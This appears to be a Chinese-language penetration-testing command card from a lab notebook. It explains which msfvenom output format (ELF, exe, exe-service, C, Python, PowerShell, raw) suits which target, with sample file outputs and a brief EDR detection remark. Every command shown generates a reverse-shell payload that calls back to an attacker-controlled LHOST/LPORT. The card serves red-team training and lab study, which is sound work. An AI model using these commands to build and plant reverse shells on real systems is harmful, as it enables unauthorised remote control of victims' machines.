# msfvenom 输出格式（R-MSF-10）

- 服务：msfvenom 载荷生成（Metasploit Framework） ｜ 端口：—（载荷回连参数为 `<LHOST>`/`<LPORT>`） ｜ 动作：按目标执行方式选择 ELF、exe、exe-service、文本/脚本与 raw 输出格式 ｜ 工具：`msfvenom`、`file` ｜ 适用系统与版本：Linux 攻击机（Kali Rolling）；msfvenom（Metasploit Framework 6.5.x，核对版本 6.5.7-dev） ｜ 前提：已确定载荷路径 ｜ 占位符：`<LHOST>`、`<LPORT>`、`<OUTFILE>` ｜ 证据状态：靶场实测

## 常用格式与适用场景

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o <OUTFILE>`
条件：目标为 Linux，需直接可执行的 ELF 时使用。
作用：`-f elf` 生成 Linux 可执行文件到 `<OUTFILE>`。
`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o <OUTFILE>`
条件：目标为 Windows，需直接双击/命令行运行的可执行文件时使用。
作用：`-f exe` 生成 Windows GUI 可执行文件到 `<OUTFILE>`。
`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe-service -o <OUTFILE>`
条件：目标为 Windows，且产物由服务控制管理器拉起时使用。
作用：`-f exe-service` 生成带服务入口导出的 Windows 服务包装可执行文件。

## 文本/脚本格式

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f c -o <OUTFILE>`
条件：需要把载荷嵌入 C 加载器编译时使用。
作用：`-f c` 输出 `unsigned char buf[]` 形式的字节数组源码，不是可直接运行的 ELF。
`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f python -o <OUTFILE>`
条件：需要把载荷嵌入 Python 加载脚本时使用。
作用：`-f python` 输出 `buf = b""` 与 `buf += b"\x..."` 拼接形式的字节串。
`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f powershell -o <OUTFILE>`
条件：需要在 Windows PowerShell 中装载载荷时使用。
作用：`-f powershell` 输出 PowerShell 装载脚本到 `<OUTFILE>`。

## raw 格式

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o <OUTFILE>`
条件：需要纯机器码做嵌入、编码或静态分析时使用。
作用：`-f raw` 输出无容器的原始机器码，后续可嵌入或配合编码器。

## 预期输出与失败分支

- `file` 对 ELF 产物输出 `ELF 64-bit LSB executable, x86-64, ... statically linked, no section header`；对 exe 输出 `PE32+ executable for MS Windows 4.00 (GUI), x86-64, 5 sections`；对 exe-service 输出 `PE32+ executable for MS Windows 4.00 (GUI), x86-64, 6 sections`。
- `exe-service` 与 `exe` 差 1 个节、体积不同，区别在于服务入口导出；Windows 侧按执行方式（直接运行 vs 被服务控制管理器拉起）选。
- `-f c` 生成的是 C 数组（含声明），不是可直接运行的 ELF，需要放进加载器编译；`-f python` 同理。
- `-f powershell` 输出 PowerShell 脚本包装；`bash` 格式在 Linux 载荷上会按平台自动选 `cmd` 架构，打印 `No arch selected, selecting arch: cmd from the payload`。
- 需要 Windows 可执行却用了 `-f elf` 或其反：格式与平台不匹配，按目标重新指定 `-f`。
- 文本格式无法直接执行：只是字节数组，另写加载代码；见 [Shellcode命令卡/生成与提取.md](../Shellcode命令卡/生成与提取.md)。

## 对应检测观测

- 生成产物落盘：命令行的 `msfvenom`、输出文件名与后续加载行为可在 EDR 遥测中关联。

## 来源与许可

- Metasploit Framework 6.5.x 靶场实测（核对版本 6.5.7-dev）；许可 BSD。
